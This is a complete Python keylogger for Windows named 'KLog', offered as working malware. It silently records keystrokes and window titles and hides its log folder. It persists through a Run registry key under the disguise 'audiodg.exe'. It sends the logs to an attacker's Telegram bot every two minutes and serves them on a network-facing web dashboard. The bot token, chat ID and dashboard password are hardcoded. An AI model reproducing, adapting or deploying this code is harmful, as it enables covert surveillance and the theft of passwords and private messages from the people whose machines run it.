#!/usr/bin/env python3
"""KLog Windows: silent keystroke log + local web dashboard + Telegram delivery."""
import os, sys, time, json, socket, threading, datetime, shutil, ctypes
from pathlib import Path
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

TOKEN        = "Ankit123@"
PORT         = 8080
BOT_TOKEN    = "9225731193:AAFpthlK0Wno0-kK76Lspf7S2pVI1rpE8c4"
CHAT_ID      = "7922373009"
UPLOAD_EVERY = 120
KEEP_DAYS    = 3

DATA = Path(os.getenv("APPDATA", Path.home())) / "KLogSvc"
DATA.mkdir(parents=True, exist_ok=True)
try: ctypes.windll.kernel32.SetFileAttributesW(str(DATA), 2)
except Exception: pass


def load_cfg():
    global TOKEN, PORT, BOT_TOKEN, CHAT_ID
    here = Path(sys.executable if getattr(sys, "frozen", False) else __file__).parent
    for p in (here / "config.json", DATA / "config.json"):
        if p.exists():
            try:
                c = json.loads(p.read_text(encoding="utf-8"))
                TOKEN = str(c.get("token", TOKEN))
                PORT = int(c.get("port", PORT))
                BOT_TOKEN = str(c.get("bot_token", BOT_TOKEN))
                CHAT_ID = str(c.get("chat_id", CHAT_ID))
                return
            except Exception:
                pass


load_cfg()

from pynput import keyboard
try:
    import win32gui
    def active():
        try: return win32gui.GetWindowText(win32gui.GetForegroundWindow())[:60]
        except Exception: return "?"
except ImportError:
    def active(): return "?"

_lock = socket.socket()
try: _lock.bind(("127.0.0.1", 47913))
except OSError: sys.exit(0)

buf, lock, last_w = [], threading.Lock(), ["?"]


def logfile():
    return DATA / f"keylog_{datetime.date.today():%Y%m%d}.txt"


def flush():
    global buf
    with lock:
        if not buf: return
        chunk, buf = "".join(buf), []
    with open(logfile(), "a", encoding="utf-8") as f:
        f.write(chunk)


def on_press(k):
    try:
        c = k.char
        if c and c.isprintable(): buf.append(c)
        return
    except AttributeError: pass
    n = str(k).replace("Key.", "")
    if   n == "enter":     buf.append("\n"); flush()
    elif n == "space":     buf.append(" ")
    elif n == "tab":       buf.append("\t")
    elif n == "backspace": buf.append("[<]")
    elif n in ("shift","shift_r","ctrl_l","ctrl_r","alt_l","alt_gr","caps_lock"): pass
    else: buf.append(f"[{n}]")


def flusher():
    while True: time.sleep(8); flush()


def watcher():
    while True:
        w = active()
        if w != last_w[0]:
            last_w[0] = w
            buf.append(f"\n\n=== {datetime.datetime.now():%H:%M:%S} | {w} ===\n")
        time.sleep(4)


def uploader():
    import requests
    while True:
        time.sleep(UPLOAD_EVERY); flush()
        if BOT_TOKEN and CHAT_ID:
            for p in sorted(DATA.glob("keylog_*.txt")):
                try:
                    with open(p, "rb") as f:
                        r = requests.post(
                            f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
                            data={"chat_id": CHAT_ID, "caption": socket.gethostname()},
                            files={"document": (p.name, f)}, timeout=90)
                    if r.ok: p.unlink()
                except Exception: pass
        cut = time.time() - KEEP_DAYS * 86400
        for p in DATA.glob("keylog_*.txt"):
            if p.stat().st_mtime < cut: p.unlink()


PAGE = """<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1"><title>KLog</title>
<style>
 body{background:#0d1117;color:#c9d1d9;font:14px ui-monospace,monospace;margin:0}
 header{display:flex;gap:8px;align-items:center;padding:10px;background:#161b22;flex-wrap:wrap;position:sticky;top:0}
 select,input,button{background:#21262d;color:#c9d1d9;border:1px solid #30363d;border-radius:6px;padding:6px}
 pre{white-space:pre-wrap;word-break:break-word;padding:12px;margin:0}
 h1{font-size:15px;margin:0;color:#4ade80}
</style>
<header><h1>KLog</h1>
<select id=d></select><input id=q placeholder="filter">
<label><input type=checkbox id=live checked> live</label>
<button id=r>refresh</button></header><pre id=o>loading</pre>
<script>
const T=new URLSearchParams(location.search).get('t')||'';
const o=document.getElementById('o'),d=document.getElementById('d'),q=document.getElementById('q');
async function days(){const r=await fetch('/api/days?t='+T);const a=await r.json();
 d.innerHTML=a.map(x=>'<option>'+x+'</option>').join('')||'<option>-</option>';}
async function load(){const r=await fetch('/api/log?t='+T+'&d='+d.value);
 let txt=await r.text();const f=q.value.trim();
 if(f)txt=txt.split('\n').filter(l=>l.includes(f)).join('\n');
 o.textContent=txt||'(empty)';
 if(document.getElementById('live').checked)o.scrollTop=o.scrollHeight;}
days().then(load);
d.onchange=load;q.oninput=load;document.getElementById('r').onclick=load;
setInterval(()=>{if(document.getElementById('live').checked)load()},3000);
</script>"""


class H(BaseHTTPRequestHandler):
    def _ok(self, body, ctype="text/plain; charset=utf-8"):
        b = body.encode() if isinstance(body, str) else body
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers(); self.wfile.write(b)

    def do_GET(self):
        u = urlparse(self.path); q = parse_qs(u.query)
        if q.get("t", [""])[0] != TOKEN:
            self.send_response(404); self.end_headers(); return
        if u.path == "/":
            return self._ok(PAGE, "text/html; charset=utf-8")
        if u.path == "/api/days":
            days = sorted(p.stem.replace("keylog_", "") for p in DATA.glob("keylog_*.txt"))
            return self._ok(json.dumps(days), "application/json")
        if u.path == "/api/log":
            p = DATA / f"keylog_{q.get('d', [''])[0]}.txt"
            return self._ok(p.read_text(encoding="utf-8") if p.exists() else "")
        self.send_response(404); self.end_headers()

    def log_message(self, *a): pass


def web():
    ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()


def install():
    exe = DATA / "audiodg.exe"
    src = Path(sys.executable if getattr(sys, "frozen", False) else __file__)
    if not getattr(sys, "frozen", False):
        exe = DATA / "klog.pyw"
        cmd = f'"{Path(sys.executable).with_name("pythonw.exe")}" "{exe}"'
    else:
        cmd = f'"{exe}"'
    if src.resolve() != exe.resolve():
        shutil.copy2(src, exe)
    import winreg
    k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
        r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(k, "KLogSvc", 0, winreg.REG_SZ, cmd)


if __name__ == "__main__":
    install()
    for fn in (flusher, watcher, uploader, web):
        threading.Thread(target=fn, daemon=True).start()
    with keyboard.Listener(on_press=on_press) as L:
        L.join()
